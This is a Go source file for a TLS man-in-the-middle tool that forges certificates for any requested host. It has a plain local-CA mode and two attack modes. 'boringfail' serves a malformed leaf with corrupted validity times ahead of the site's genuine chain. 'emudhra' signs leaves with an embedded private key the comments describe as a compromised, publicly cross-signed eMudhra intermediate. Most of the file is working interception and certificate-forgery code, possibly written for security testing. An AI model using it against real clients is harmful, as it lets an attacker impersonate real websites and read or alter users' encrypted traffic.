package main

import (
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"crypto/x509/pkix"
	_ "embed"
	"encoding/pem"
	"errors"
	"fmt"
	"math/big"
	"net"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"time"
)

// emudhraChainPEM is the compromised eMudhra bundle from mitmproxy
// (certs.EMUDHRA_CHAIN_PEM, PR #8500 / #8503):
// EM OV TLS CA - G3C private key (P-384, d=4) + emSign-issued intermediate
// + emSign Root TLS CA - G3 cross-signed by emSign ECC Root CA - G3
// + intermediate cross-signed by Sectigo AAA Certificate Services.
//
//go:embed emudhra_chain.pem
var emudhraChainPEM []byte

type chainEntry struct {
	der     [][]byte
	subject string
	issuer  string
	expires time.Time
}

type CertManager struct {
	cfg         *Config
	caCert      *x509.Certificate
	caKey       *ecdsa.PrivateKey
	caPEM       []byte
	attackerKey *ecdsa.PrivateKey

	// Compromised eMudhra intermediate (mitmproxy PR #8500/#8503).
	emudhraKey   *ecdsa.PrivateKey
	emudhraCerts []*x509.Certificate

	mu         sync.Mutex
	certCache  map[string]certCacheEntry
	chainCache map[string]chainEntry
	leafCache  map[string]leafCacheEntry
	stopped    chan struct{}
	stopOnce   sync.Once

	inflightMu sync.Mutex
	inflight   map[string]*chainCall
}

type chainCall struct {
	done  chan struct{}
	entry chainEntry
	err   error
}

type certCacheEntry struct {
	cert    *tls.Certificate
	expires time.Time
}

type leafCacheEntry struct {
	leaf *malformedLeaf
}

const certCacheMaxEntries = 1024

type malformedLeaf struct {
	der   []byte
	valid *x509.Certificate
}

func NewCertManager(cfg *Config) (*CertManager, error) {
	if err := os.MkdirAll(cfg.CADir, 0700); err != nil {
		return nil, err
	}
	caCert, caKey, caPEM, err := loadOrCreateCA(cfg.CADir)
	if err != nil {
		return nil, err
	}
	attackerKey, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return nil, err
	}
	eKey, eCerts, err := loadEmudhraChain(emudhraChainPEM)
	if err != nil {
		return nil, fmt.Errorf("emudhra chain: %w", err)
	}
	cm := &CertManager{
		cfg:          cfg,
		caCert:       caCert,
		caKey:        caKey,
		caPEM:        caPEM,
		attackerKey:  attackerKey,
		emudhraKey:   eKey,
		emudhraCerts: eCerts,
		certCache:    make(map[string]certCacheEntry),
		chainCache:   make(map[string]chainEntry),
		leafCache:    make(map[string]leafCacheEntry),
		stopped:      make(chan struct{}),
		inflight:     make(map[string]*chainCall),
	}
	cm.startJanitor()
	return cm, nil
}

func (cm *CertManager) startJanitor() {
	go func() {
		t := time.NewTicker(time.Minute)
		defer t.Stop()
		for {
			select {
			case <-cm.stopped:
				return
			case now := <-t.C:
				cm.mu.Lock()
				for k, e := range cm.certCache {
					if now.After(e.expires) {
						delete(cm.certCache, k)
					}
				}
				for k, e := range cm.chainCache {
					if now.After(e.expires) {
						delete(cm.chainCache, k)
					}
				}
				cm.mu.Unlock()
			}
		}
	}()
}

func (cm *CertManager) Close() {
	cm.stopOnce.Do(func() { close(cm.stopped) })
}

// evictCertCacheIfFullLocked clears expired entries; if still at the hard cap,
// resets the map to bound memory under random-SNI scans.
func (cm *CertManager) evictCertCacheIfFullLocked() {
	if len(cm.certCache) < certCacheMaxEntries {
		return
	}
	now := time.Now()
	for k, e := range cm.certCache {
		if now.After(e.expires) {
			delete(cm.certCache, k)
		}
	}
	if len(cm.certCache) >= certCacheMaxEntries {
		cm.certCache = make(map[string]certCacheEntry, 64)
	}
}

func loadOrCreateCA(dir string) (*x509.Certificate, *ecdsa.PrivateKey, []byte, error) {
	certPath := filepath.Join(dir, "ca.crt")
	keyPath := filepath.Join(dir, "ca.key")

	certPEM, certErr := os.ReadFile(certPath)
	keyPEM, keyErr := os.ReadFile(keyPath)
	if certErr == nil && keyErr == nil {
		block, _ := pem.Decode(certPEM)
		if block == nil {
			return nil, nil, nil, errors.New("invalid ca.crt")
		}
		cert, err := x509.ParseCertificate(block.Bytes)
		if err != nil {
			return nil, nil, nil, fmt.Errorf("parse ca.crt: %w", err)
		}
		kb, _ := pem.Decode(keyPEM)
		if kb == nil {
			return nil, nil, nil, errors.New("invalid ca.key")
		}
		var key *ecdsa.PrivateKey
		if k, err := x509.ParsePKCS8PrivateKey(kb.Bytes); err == nil {
			key, _ = k.(*ecdsa.PrivateKey)
		} else if k, err := x509.ParseECPrivateKey(kb.Bytes); err == nil {
			key = k
		}
		if key == nil {
			return nil, nil, nil, errors.New("unsupported ca.key")
		}
		return cert, key, certPEM, nil
	}

	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return nil, nil, nil, err
	}
	serial, err := rand.Int(rand.Reader, new(big.Int).Lsh(big.NewInt(1), 128))
	if err != nil {
		return nil, nil, nil, err
	}
	now := time.Now()
	tmpl := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: "mitmcap Root CA", Organization: []string{"mitmcap"}},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.AddDate(10, 0, 0),
		KeyUsage:              x509.KeyUsageCertSign | x509.KeyUsageCRLSign | x509.KeyUsageDigitalSignature,
		BasicConstraintsValid: true,
		IsCA:                  true,
		MaxPathLen:            0,
		MaxPathLenZero:        true,
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &key.PublicKey, key)
	if err != nil {
		return nil, nil, nil, err
	}
	cert, err := x509.ParseCertificate(der)
	if err != nil {
		return nil, nil, nil, err
	}
	certPEM = pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: der})
	keyDER, err := x509.MarshalPKCS8PrivateKey(key)
	if err != nil {
		return nil, nil, nil, err
	}
	keyPEM = pem.EncodeToMemory(&pem.Block{Type: "PRIVATE KEY", Bytes: keyDER})
	if err := os.WriteFile(certPath, certPEM, 0644); err != nil {
		return nil, nil, nil, err
	}
	if err := os.WriteFile(keyPath, keyPEM, 0600); err != nil {
		return nil, nil, nil, err
	}
	return cert, key, certPEM, nil
}

func normalizeHost(host string) string {
	host = strings.TrimSpace(host)
	if h, _, err := net.SplitHostPort(host); err == nil {
		host = h
	}
	host = strings.Trim(host, "[]")
	host = strings.ToLower(strings.TrimSuffix(host, "."))
	return host
}

func (cm *CertManager) CAPEM() []byte {
	out := make([]byte, len(cm.caPEM))
	copy(out, cm.caPEM)
	return out
}

// GetCertificate returns a certificate chain for the client handshake.
// dialAddr (optional, e.g. SO_ORIGINAL_DST) is used to fetch the genuine chain
// from the exact edge IP the client intended to reach, without extra DNS lookups.
// For mode "emudhra", emudhraOld reorders the intermediates so that the
// Sectigo AAA cross-sign comes first (mitmproxy --emudhra-old behaviour,
// needed by older OpenSSL trust stores that do not backtrack).
func (cm *CertManager) GetCertificate(host, port, mode, dialTarget string, emudhraOld bool) (*tls.Certificate, error) {
	host = normalizeHost(host)
	if host == "" {
		return nil, errors.New("empty host")
	}
	if port == "" {
		port = "443"
	}
	if dialTarget != "" {
		if _, _, err := net.SplitHostPort(dialTarget); err != nil {
			dialTarget = ""
		}
	}
	key := mode + "|" + host + "|" + port + "|" + dialTarget
	if mode == "emudhra" && emudhraOld {
		key += "|aaa"
	}
	cm.mu.Lock()
	if e, ok := cm.certCache[key]; ok && time.Now().Before(e.expires) {
		cm.mu.Unlock()
		return e.cert, nil
	}
	cm.mu.Unlock()

	switch mode {
	case "boringfail":
		chain, err := cm.getChain(host, port, dialTarget)
		if err != nil {
			logRate("chain-fetch|"+host+"|"+port, "boringfail: cannot fetch genuine chain for %s:%s: %v; falling back to CA", host, port, err)
			return cm.buildCALeaf(host, key)
		}
		ml, err := cm.malformedLeafFor(host)
		if err != nil {
			return nil, err
		}
		certs := make([][]byte, 0, 1+len(chain.der))
		certs = append(certs, ml.der)
		certs = append(certs, chain.der...)
		c := &tls.Certificate{
			Certificate: certs,
			PrivateKey:  cm.attackerKey,
			Leaf:        ml.valid,
		}
		cm.mu.Lock()
		cm.evictCertCacheIfFullLocked()
		cm.certCache[key] = certCacheEntry{cert: c, expires: chain.expires}
		cm.mu.Unlock()
		return c, nil
	case "ca":
		return cm.buildCALeaf(host, key)
	case "emudhra":
		return cm.buildEmudhraLeaf(host, key, emudhraOld)
	default:
		return nil, fmt.Errorf("unsupported interception mode %q", mode)
	}
}

func (cm *CertManager) buildCALeaf(host, cacheKey string) (*tls.Certificate, error) {
	cm.mu.Lock()
	if e, ok := cm.certCache[cacheKey]; ok && time.Now().Before(e.expires) {
		cm.mu.Unlock()
		return e.cert, nil
	}
	cm.mu.Unlock()

	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return nil, err
	}
	serial, err := rand.Int(rand.Reader, new(big.Int).Lsh(big.NewInt(1), 128))
	if err != nil {
		return nil, err
	}
	now := time.Now()
	cn := host
	if len(cn) > 64 {
		cn = cn[:64]
	}
	tmpl := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: cn},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.AddDate(1, 0, 0),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	if ip := net.ParseIP(host); ip != nil {
		tmpl.IPAddresses = []net.IP{ip}
	} else {
		tmpl.DNSNames = []string{host}
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, cm.caCert, &key.PublicKey, cm.caKey)
	if err != nil {
		return nil, err
	}
	leaf, err := x509.ParseCertificate(der)
	if err != nil {
		return nil, err
	}
	c := &tls.Certificate{
		Certificate: [][]byte{der, cm.caCert.Raw},
		PrivateKey:  key,
		Leaf:        leaf,
	}
	cm.mu.Lock()
	cm.evictCertCacheIfFullLocked()
	cm.certCache[cacheKey] = certCacheEntry{cert: c, expires: time.Now().Add(10 * time.Minute)}
	cm.mu.Unlock()
	return c, nil
}

// buildEmudhraLeaf signs a leaf certificate for host with the compromised
// eMudhra intermediate key (mitmproxy PR #8500). The served chain is
// [leaf, intermediate...] with all three bundled intermediates so that
// path-building stacks can use emSign ECC Root CA - G3, emSign Root TLS CA - G3
// or Sectigo AAA Certificate Services as trust anchor. With aaaFirst the AAA
// cross-sign is moved to the front for older OpenSSL trust stores (PR #8503).
func (cm *CertManager) buildEmudhraLeaf(host, cacheKey string, aaaFirst bool) (*tls.Certificate, error) {
	cm.mu.Lock()
	if e, ok := cm.certCache[cacheKey]; ok && time.Now().Before(e.expires) {
		cm.mu.Unlock()
		return e.cert, nil
	}
	cm.mu.Unlock()

	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return nil, err
	}
	serial, err := rand.Int(rand.Reader, new(big.Int).Lsh(big.NewInt(1), 128))
	if err != nil {
		return nil, err
	}
	now := time.Now()
	cn := host
	if len(cn) > 64 {
		cn = cn[:64]
	}
	issuer := cm.emudhraCerts[0]
	tmpl := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: cn, Organization: []string{"eMudhra Inc"}},
		NotBefore:             now.Add(-time.Hour),
		NotAfter:              now.AddDate(1, 0, 0),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	if ip := net.ParseIP(host); ip != nil {
		tmpl.IPAddresses = []net.IP{ip}
	} else {
		tmpl.DNSNames = []string{host}
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, issuer, &key.PublicKey, cm.emudhraKey)
	if err != nil {
		return nil, err
	}
	leaf, err := x509.ParseCertificate(der)
	if err != nil {
		return nil, err
	}
	g3c := cm.emudhraCerts[0]
	rootCross := cm.emudhraCerts[1]
	g3cAAA := cm.emudhraCerts[2]
	chain := [][]byte{der}
	if aaaFirst {
		chain = append(chain, g3cAAA.Raw, g3c.Raw, rootCross.Raw)
	} else {
		chain = append(chain, g3c.Raw, rootCross.Raw, g3cAAA.Raw)
	}
	c := &tls.Certificate{
		Certificate: chain,
		PrivateKey:  key,
		Leaf:        leaf,
	}
	cm.mu.Lock()
	cm.evictCertCacheIfFullLocked()
	cm.certCache[cacheKey] = certCacheEntry{cert: c, expires: time.Now().Add(10 * time.Minute)}
	cm.mu.Unlock()
	return c, nil
}

func (cm *CertManager) malformedLeafFor(host string) (*malformedLeaf, error) {
	host = normalizeHost(host)
	cm.mu.Lock()
	if ml, ok := cm.leafCache[host]; ok {
		cm.mu.Unlock()
		return ml.leaf, nil
	}
	cm.mu.Unlock()

	serial, err := rand.Int(rand.Reader, new(big.Int).Lsh(big.NewInt(1), 128))
	if err != nil {
		return nil, err
	}
	now := time.Now()
	cn := host
	if len(cn) > 64 {
		cn = cn[:64]
	}
	tmpl := &x509.Certificate{
		SerialNumber:          serial,
		Subject:               pkix.Name{CommonName: cn},
		NotBefore:             now.Add(-24 * time.Hour),
		NotAfter:              now.AddDate(1, 0, 0),
		KeyUsage:              x509.KeyUsageDigitalSignature,
		ExtKeyUsage:           []x509.ExtKeyUsage{x509.ExtKeyUsageServerAuth},
		BasicConstraintsValid: true,
	}
	if ip := net.ParseIP(host); ip != nil {
		tmpl.IPAddresses = []net.IP{ip}
	} else {
		tmpl.DNSNames = []string{host}
	}
	der, err := x509.CreateCertificate(rand.Reader, tmpl, tmpl, &cm.attackerKey.PublicKey, cm.attackerKey)
	if err != nil {
		return nil, err
	}
	valid, err := x509.ParseCertificate(der)
	if err != nil {
		return nil, err
	}
	bad, err := corruptValidityTimes(der)
	if err != nil {
		return nil, err
	}
	ml := &malformedLeaf{der: bad, valid: valid}
	cm.mu.Lock()
	if len(cm.leafCache) >= certCacheMaxEntries {
		cm.leafCache = make(map[string]leafCacheEntry, 64)
	}
	cm.leafCache[host] = leafCacheEntry{leaf: ml}
	cm.mu.Unlock()
	return ml, nil
}

func (cm *CertManager) PrefetchChain(host, port, dialTarget string) error {
	_, err := cm.getChain(host, port, dialTarget)
	return err
}

func (cm *CertManager) getChain(host, port, dialTarget string) (chainEntry, error) {
	key := host + "|" + port + "|" + dialTarget
	cm.mu.Lock()
	if e, ok := cm.chainCache[key]; ok && time.Now().Before(e.expires) {
		cm.mu.Unlock()
		return e, nil
	}
	cm.mu.Unlock()

	// Coalesce concurrent first-time fetches for the same host/port/dialTarget.
	cm.inflightMu.Lock()
	if call, ok := cm.inflight[key]; ok {
		cm.inflightMu.Unlock()
		<-call.done
		return call.entry, call.err
	}
	call := &chainCall{done: make(chan struct{})}
	cm.inflight[key] = call
	cm.inflightMu.Unlock()

	entry, err := cm.fetchChain(host, port, dialTarget)

	cm.inflightMu.Lock()
	call.entry, call.err = entry, err
	delete(cm.inflight, key)
	close(call.done)
	cm.inflightMu.Unlock()
	return entry, err
}

func (cm *CertManager) fetchChain(host, port, dialTarget string) (chainEntry, error) {
	key := host + "|" + port + "|" + dialTarget
	addr := net.JoinHostPort(host, port)
	if dialTarget != "" {
		addr = dialTarget
	}
	dialer := &net.Dialer{Timeout: cm.cfg.UpstreamTimeout}
	conn, err := tls.DialWithDialer(dialer, "tcp", addr, &tls.Config{
		InsecureSkipVerify: true,
		ServerName:         host,
		MinVersion:         tls.VersionTLS12,
		NextProtos:         []string{"h2", "http/1.1"},
	})
	if err != nil {
		return chainEntry{}, err
	}
	defer conn.Close()
	state := conn.ConnectionState()
	if len(state.PeerCertificates) == 0 {
		return chainEntry{}, fmt.Errorf("no certificate chain from %s:%s", host, port)
	}
	entry := chainEntry{
		subject: state.PeerCertificates[0].Subject.String(),
		issuer:  state.PeerCertificates[0].Issuer.String(),
		expires: time.Now().Add(10 * time.Minute),
	}
	for _, c := range state.PeerCertificates {
		raw := make([]byte, len(c.Raw))
		copy(raw, c.Raw)
		entry.der = append(entry.der, raw)
	}
	cm.mu.Lock()
	if len(cm.chainCache) >= certCacheMaxEntries {
		cm.chainCache = make(map[string]chainEntry, 64)
	}
	cm.chainCache[key] = entry
	cm.mu.Unlock()
	return entry, nil
}

func (cm *CertManager) ChainInfo(host, port, dialTarget string) (subject, issuer string, n int) {
	host = normalizeHost(host)
	if port == "" {
		port = "443"
	}
	cm.mu.Lock()
	defer cm.mu.Unlock()
	for _, key := range []string{host + "|" + port + "|" + dialTarget, host + "|" + port + "|"} {
		if e, ok := cm.chainCache[key]; ok && time.Now().Before(e.expires) {
			return e.subject, e.issuer, len(e.der)
		}
	}
	return "", "", 0
}

// corruptValidityTimes replaces the contents of the two validity time fields
// with 'X' while preserving DER lengths, mirroring the mitmproxy PR's helper.
func corruptValidityTimes(der []byte) ([]byte, error) {
	d := make([]byte, len(der))
	copy(d, der)

	readTLV := func(off int) (tag byte, contentStart, length, next int, err error) {
		if off+2 > len(d) {
			return 0, 0, 0, 0, errors.New("truncated DER TLV")
		}
		tag = d[off]
		p := off + 1
		l := int(d[p])
		p++
		if l&0x80 != 0 {
			n := l & 0x7f
			if n == 0 || n > 4 || p+n > len(d) {
				return 0, 0, 0, 0, errors.New("unsupported DER length")
			}
			length = 0
			for i := 0; i < n; i++ {
				length = length<<8 | int(d[p+i])
			}
			p += n
		} else {
			length = l
		}
		if p+length > len(d) {
			return 0, 0, 0, 0, errors.New("DER TLV exceeds buffer")
		}
		return tag, p, length, p + length, nil
	}

	type child struct {
		tag           byte
		start, length int
	}
	children := func(start, end int) ([]child, error) {
		var out []child
		p := start
		for p < end {
			tag, cstart, length, next, err := readTLV(p)
			if err != nil {
				return nil, err
			}
			out = append(out, child{tag: tag, start: cstart, length: length})
			p = next
		}
		if p != end {
			return nil, errors.New("DER children do not align")
		}
		return out, nil
	}

	tag, p, length, _, err := readTLV(0)
	if err != nil {
		return nil, err
	}
	if tag != 0x30 {
		return nil, errors.New("certificate is not a DER SEQUENCE")
	}
	top, err := children(p, p+length)
	if err != nil {
		return nil, err
	}
	if len(top) == 0 || top[0].tag != 0x30 {
		return nil, errors.New("missing TBSCertificate")
	}
	tbs := top[0]
	kids, err := children(tbs.start, tbs.start+tbs.length)
	if err != nil {
		return nil, err
	}
	idx := 0
	if len(kids) > 0 && kids[0].tag == 0xA0 {
		idx = 1
	}
	if len(kids) <= idx+3 {
		return nil, errors.New("TBSCertificate has no validity field")
	}
	validity := kids[idx+3]
	if validity.tag != 0x30 {
		return nil, errors.New("validity is not a SEQUENCE")
	}
	times, err := children(validity.start, validity.start+validity.length)
	if err != nil {
		return nil, err
	}
	if len(times) < 2 {
		return nil, errors.New("validity has fewer than two times")
	}
	for _, t := range times[:2] {
		if t.tag != 0x17 && t.tag != 0x18 {
			return nil, fmt.Errorf("unexpected time tag 0x%02x", t.tag)
		}
		if t.length == 0 {
			return nil, errors.New("zero-length time")
		}
		for i := 0; i < t.length; i++ {
			d[t.start+i] = 'X'
		}
	}
	return d, nil
}
